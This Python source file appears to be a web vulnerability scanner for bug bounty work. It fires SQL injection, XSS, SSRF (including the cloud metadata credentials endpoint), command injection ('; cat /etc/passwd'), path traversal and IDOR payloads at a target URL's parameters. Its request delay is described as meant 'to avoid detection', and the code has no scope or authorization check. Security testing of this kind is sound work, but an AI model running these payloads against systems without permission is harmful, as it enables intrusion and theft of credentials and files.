"""
Vulnerability Detection Engine for Bug Bounty AI
Detects common web vulnerabilities: SQLi, XSS, SSRF, IDOR, etc.
"""

import requests
import re
import time
from typing import List, Dict, Optional
from dataclasses import dataclass
from enum import Enum
from urllib.parse import urljoin, urlparse, parse_qs, quote as url_quote


class Severity(Enum):
    """Vulnerability severity levels"""
    CRITICAL = "Critical"
    HIGH = "High"
    MEDIUM = "Medium"
    LOW = "Low"
    INFO = "Informational"


@dataclass
class Vulnerability:
    """Represents a discovered vulnerability"""
    vuln_type: str
    severity: Severity
    url: str
    parameter: str
    payload: str
    evidence: str
    description: str
    remediation: str
    cwe_id: Optional[str] = None
    cvss_score: Optional[float] = None


class VulnDetector:
    """
    Vulnerability detection engine
    
    Usage:
        detector = VulnDetector()
        vulns = detector.scan_url("https://example.com/page?id=1")
    """
    
    def __init__(self, timeout: int = 10, delay: float = 0.5):
        """
        Initialize vulnerability detector
        
        Args:
            timeout: Request timeout in seconds
            delay: Delay between requests to avoid detection
        """
        self.timeout = timeout
        self.delay = delay
        self.session = requests.Session()
        self.session.headers.update({
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'
        })
        self.vulnerabilities: List[Vulnerability] = []
    
    def scan_url(self, url: str) -> List[Vulnerability]:
        """
        Scan a URL for vulnerabilities
        
        Args:
            url: Target URL
            
        Returns:
            List of discovered vulnerabilities
        """
        print(f"[*] Scanning {url}")
        
        # Parse URL to get parameters
        parsed = urlparse(url)
        params = parse_qs(parsed.query)
        
        if not params:
            print("[-] No parameters found to test")
            return []
        
        vulns = []
        
        # Test each parameter
        for param in params:
            # SQL Injection
            sqli_vulns = self.test_sqli(url, param)
            vulns.extend(sqli_vulns)
            
            # XSS
            xss_vulns = self.test_xss(url, param)
            vulns.extend(xss_vulns)
            
            # SSRF
            ssrf_vulns = self.test_ssrf(url, param)
            vulns.extend(ssrf_vulns)
            
            # IDOR
            idor_vulns = self.test_idor(url, param)
            vulns.extend(idor_vulns)
            
            # Command Injection
            cmdi_vulns = self.test_command_injection(url, param)
            vulns.extend(cmdi_vulns)
            
            # Path Traversal
            lfi_vulns = self.test_path_traversal(url, param)
            vulns.extend(lfi_vulns)
            
            time.sleep(self.delay)
        
        self.vulnerabilities.extend(vulns)
        return vulns
    
    def test_sqli(self, url: str, param: str) -> List[Vulnerability]:
        """
        Test for SQL Injection
        
        Args:
            url: Target URL
            parameter to test
            
        Returns:
            List of SQL injection vulnerabilities
        """
        print(f"    [*] Testing SQLi on parameter: {param}")
        
        vulns = []
        
        payloads = {
            'error_based': [
                "'",
                "''",
                "' OR '1'='1",
                "' OR '1'='1'--",
                "' OR '1'='1'#",
                "') OR ('1'='1",
                "1' ORDER BY 100--",
                "1' UNION SELECT NULL--",
            ],
            'blind_boolean': [
                "' AND 1=1--",
                "' AND 1=2--",
                "1 AND 1=1",
                "1 AND 1=2",
            ],
            'blind_time': [
                "' AND SLEEP(5)--",
                "'; WAITFOR DELAY '0:0:5'--",
                "' AND pg_sleep(5)--",
            ]
        }
        
        sql_errors = [
            'sql syntax', 'mysql_fetch', 'sqlite3', 'postgresql',
            'ora-', 'microsoft jet', 'odbc', 'sql command',
            'unterminated', 'quoted string', 'valid mysql',
            'your sql syntax', 'mysql_num_rows', 'pg_query',
            'sqlite', 'database error', 'sql error'
        ]
        
        for attack_type, payload_list in payloads.items():
            for payload in payload_list:
                try:
                    # Make request with payload
                    test_url = url.replace(f"{param}=", f"{param}={payload}")
                    response = self.session.get(test_url, timeout=self.timeout)
                    
                    # Check for SQL errors
                    response_lower = response.text.lower()
                    for error in sql_errors:
                        if error in response_lower:
                            vulns.append(Vulnerability(
                                vuln_type="SQL Injection",
                                severity=Severity.CRITICAL,
                                url=url,
                                parameter=param,
                                payload=payload,
                                evidence=response.text[:200],
                                description=f"SQL Injection vulnerability found using {attack_type} technique",
                                remediation="Use parameterized queries or prepared statements",
                                cwe_id="CWE-89",
                                cvss_score=9.8
                            ))
                            print(f"    [!] SQLi found: {attack_type}")
                            return vulns  # Return on first find
                    
                    # For blind SQLi, check response differences
                    if attack_type == 'blind_boolean':
                        # You would compare response lengths here
                        pass
                    
                    time.sleep(self.delay)
                    
                except Exception as e:
                    continue
        
        return vulns
    
    def test_xss(self, url: str, param: str) -> List[Vulnerability]:
        """
        Test for Cross-Site Scripting (XSS)
        
        Args:
            url: Target URL
            param: Parameter to test
            
        Returns:
            List of XSS vulnerabilities
        """
        print(f"    [*] Testing XSS on parameter: {param}")
        
        vulns = []
        
        payloads = [
            '<script>alert(1)</script>',
            '<script>alert("XSS")</script>',
            '<img src=x onerror=alert(1)>',
            '<svg onload=alert(1)>',
            '"><script>alert(1)</script>',
            "'-alert(1)-'",
            'javascript:alert(1)',
            '<iframe src="javascript:alert(1)">',
            '<body onload=alert(1)>',
            '"><img src=x onerror=alert(1)>',
        ]
        
        for payload in payloads:
            try:
                test_url = url.replace(f"{param}=", f"{param}={url_quote(payload)}")
                response = self.session.get(test_url, timeout=self.timeout)
                
                # Check if payload is reflected
                if payload in response.text:
                    # Determine XSS type
                    xss_type = self._determine_xss_type(response.text, payload)
                    
                    vulns.append(Vulnerability(
                        vuln_type=f"Cross-Site Scripting ({xss_type})",
                        severity=Severity.HIGH,
                        url=url,
                        parameter=param,
                        payload=payload,
                        evidence=self._extract_xss_context(response.text, payload),
                        description=f"Reflected XSS vulnerability found ({xss_type})",
                        remediation="Encode all user input and implement Content Security Policy",
                        cwe_id="CWE-79",
                        cvss_score=6.1
                    ))
                    print(f"    [!] XSS found: {xss_type}")
                    return vulns
                
                time.sleep(self.delay)
                
            except Exception as e:
                continue
        
        return vulns
    
    def _determine_xss_type(self, content: str, payload: str) -> str:
        """Determine the type of XSS"""
        if '<script>' in payload:
            return "Reflected Script"
        elif 'onerror' in payload or 'onload' in payload:
            return "Event Handler"
        elif 'javascript:' in payload:
            return "JavaScript URI"
        else:
            return "Generic"
    
    def _extract_xss_context(self, content: str, payload: str) -> str:
        """Extract context around the XSS payload"""
        idx = content.find(payload)
        if idx != -1:
            start = max(0, idx - 50)
            end = min(len(content), idx + len(payload) + 50)
            return f"...{content[start:end]}..."
        return content[:200]
    
    def test_ssrf(self, url: str, param: str) -> List[Vulnerability]:
        """
        Test for Server-Side Request Forgery (SSRF)
        
        Args:
            url: Target URL
            param: Parameter to test
            
        Returns:
            List of SSRF vulnerabilities
        """
        print(f"    [*] Testing SSRF on parameter: {param}")
        
        vulns = []
        
        payloads = [
            'http://169.254.169.254/latest/meta-data/',
            'http://169.254.169.254/latest/meta-data/iam/security-credentials/',
            'http://localhost:8080',
            'http://127.0.0.1:8080',
            'file:///etc/passwd',
            'file:///proc/self/environ',
            'dict://localhost:6379/info',
            'gopher://localhost:6379/_INFO',
        ]
        
        ssrf_indicators = [
            'ami-id', 'instance-id', 'iam/security-credentials',
            'root:x:0:0', '/bin/bash', 'AWS_ACCESS_KEY',
        ]
        
        for payload in payloads:
            try:
                test_url = url.replace(f"{param}=", f"{param}={url_quote(payload)}")
                response = self.session.get(test_url, timeout=self.timeout)
                
                # Check for SSRF indicators
                for indicator in ssrf_indicators:
                    if indicator in response.text:
                        vulns.append(Vulnerability(
                            vuln_type="Server-Side Request Forgery (SSRF)",
                            severity=Severity.CRITICAL,
                            url=url,
                            parameter=param,
                            payload=payload,
                            evidence=response.text[:200],
                            description="SSRF vulnerability allowing access to internal resources",
                            remediation="Implement URL validation and allowlist trusted domains",
                            cwe_id="CWE-918",
                            cvss_score=9.8
                        ))
                        print(f"    [!] SSRF found with payload: {payload[:30]}...")
                        return vulns
                
                time.sleep(self.delay)
                
            except Exception as e:
                continue
        
        return vulns
    
    def test_idor(self, url: str, param: str) -> List[Vulnerability]:
        """
        Test for Insecure Direct Object Reference (IDOR)
        
        Args:
            url: Target URL
            param: Parameter to test
            
        Returns:
            List of IDOR vulnerabilities
        """
        print(f"    [*] Testing IDOR on parameter: {param}")
        
        vulns = []
        
        # Check if parameter looks like an ID
        id_patterns = ['id', 'user', 'account', 'profile', 'file', 'doc']
        
        if not any(pattern in param.lower() for pattern in id_patterns):
            return vulns
        
        try:
            # Get baseline response
            baseline_response = self.session.get(url, timeout=self.timeout)
            baseline_length = len(baseline_response.text)
            
            # Test incremental values
            for i in range(1, 6):
                test_url = url.replace(f"{param}=", f"{param}={i}")
                response = self.session.get(test_url, timeout=self.timeout)
                
                # Check if different content is returned
                if (response.status_code == 200 and 
                    len(response.text) > 100 and
                    abs(len(response.text) - baseline_length) > 50):
                    
                    vulns.append(Vulnerability(
                        vuln_type="Insecure Direct Object Reference (IDOR)",
                        severity=Severity.HIGH,
                        url=url,
                        parameter=param,
                        payload=str(i),
                        evidence=f"Response length changed: {baseline_length} -> {len(response.text)}",
                        description="IDOR vulnerability allowing access to other users' data",
                        remediation="Implement proper authorization checks and use indirect references",
                        cwe_id="CWE-639",
                        cvss_score=7.5
                    ))
                    print(f"    [!] Potential IDOR found")
                    return vulns
                
                time.sleep(self.delay)
            
        except Exception as e:
            pass
        
        return vulns
    
    def test_command_injection(self, url: str, param: str) -> List[Vulnerability]:
        """
        Test for Command Injection
        
        Args:
            url: Target URL
            param: Parameter to test
            
        Returns:
            List of command injection vulnerabilities
        """
        print(f"    [*] Testing Command Injection on parameter: {param}")
        
        vulns = []
        
        payloads = [
            '; ls',
            '| ls',
            '|| ls',
            '& ls',
            '&& ls',
            '$(ls)',
            '`ls`',
            '; cat /etc/passwd',
            '| cat /etc/passwd',
        ]
        
        cmd_outputs = ['root:', 'bin:', 'daemon:', '/bin/bash']
        
        for payload in payloads:
            try:
                test_url = url.replace(f"{param}=", f"{param}={url_quote(payload)}")
                response = self.session.get(test_url, timeout=self.timeout)
                
                # Check for command output
                for output in cmd_outputs:
                    if output in response.text:
                        vulns.append(Vulnerability(
                            vuln_type="Command Injection",
                            severity=Severity.CRITICAL,
                            url=url,
                            parameter=param,
                            payload=payload,
                            evidence=response.text[:200],
                            description="OS Command Injection vulnerability",
                            remediation="Avoid passing user input to system commands; use parameterized APIs",
                            cwe_id="CWE-78",
                            cvss_score=9.8
                        ))
                        print(f"    [!] Command Injection found")
                        return vulns
                
                time.sleep(self.delay)
                
            except Exception as e:
                continue
        
        return vulns
    
    def test_path_traversal(self, url: str, param: str) -> List[Vulnerability]:
        """
        Test for Path Traversal / Local File Inclusion
        
        Args:
            url: Target URL
            param: Parameter to test
            
        Returns:
            List of path traversal vulnerabilities
        """
        print(f"    [*] Testing Path Traversal on parameter: {param}")
        
        vulns = []
        
        payloads = [
            '../../../etc/passwd',
            '..%2f..%2f..%2fetc/passwd',
            '....//....//....//etc/passwd',
            '..\\..\\..\\windows\\system32\\config\\sam',
            '/etc/passwd%00',
        ]
        
        file_indicators = ['root:x:0:0', '/bin/bash', '[boot loader]']
        
        for payload in payloads:
            try:
                test_url = url.replace(f"{param}=", f"{param}={url_quote(payload)}")
                response = self.session.get(test_url, timeout=self.timeout)
                
                # Check for file content
                for indicator in file_indicators:
                    if indicator in response.text:
                        vulns.append(Vulnerability(
                            vuln_type="Path Traversal / Local File Inclusion",
                            severity=Severity.CRITICAL,
                            url=url,
                            parameter=param,
                            payload=payload,
                            evidence=response.text[:200],
                            description="Path traversal vulnerability allowing file system access",
                            remediation="Validate and sanitize file paths; use chroot/jails",
                            cwe_id="CWE-22",
                            cvss_score=9.8
                        ))
                        print(f"    [!] Path Traversal found")
                        return vulns
                
                time.sleep(self.delay)
                
            except Exception as e:
                continue
        
        return vulns
    
    def scan_multiple_urls(self, urls: List[str]) -> List[Vulnerability]:
        """
        Scan multiple URLs
        
        Args:
            urls: List of URLs to scan
            
        Returns:
            List of all vulnerabilities
        """
        all_vulns = []
        
        for url in urls:
            vulns = self.scan_url(url)
            all_vulns.extend(vulns)
        
        return all_vulns
    
    def generate_report(self) -> Dict:
        """Generate vulnerability report"""
        report = {
            'total_vulnerabilities': len(self.vulnerabilities),
            'by_severity': {
                'Critical': len([v for v in self.vulnerabilities if v.severity == Severity.CRITICAL]),
                'High': len([v for v in self.vulnerabilities if v.severity == Severity.HIGH]),
                'Medium': len([v for v in self.vulnerabilities if v.severity == Severity.MEDIUM]),
                'Low': len([v for v in self.vulnerabilities if v.severity == Severity.LOW]),
            },
            'vulnerabilities': [
                {
                    'type': v.vuln_type,
                    'severity': v.severity.value,
                    'url': v.url,
                    'parameter': v.parameter,
                    'payload': v.payload,
                    'evidence': v.evidence,
                    'description': v.description,
                    'remediation': v.remediation,
                    'cwe_id': v.cwe_id,
                    'cvss_score': v.cvss_score,
                }
                for v in self.vulnerabilities
            ]
        }
        
        return report


# Convenience function
def quick_scan(url: str) -> List[Vulnerability]:
    """Quick vulnerability scan"""
    detector = VulnDetector()
    return detector.scan_url(url)


if __name__ == "__main__":
    import sys
    import json
    
    if len(sys.argv) > 1:
        url = sys.argv[1]
        vulns = quick_scan(url)
        
        print(f"\n{'='*60}")
        print(f"Found {len(vulns)} vulnerabilities")
        print(f"{'='*60}\n")
        
        for v in vulns:
            print(f"Type: {v.vuln_type}")
            print(f"Severity: {v.severity.value}")
            print(f"URL: {v.url}")
            print(f"Parameter: {v.parameter}")
            print(f"Payload: {v.payload}")
            print(f"{'-'*40}")
    else:
        print("Usage: python scanner.py <url>")
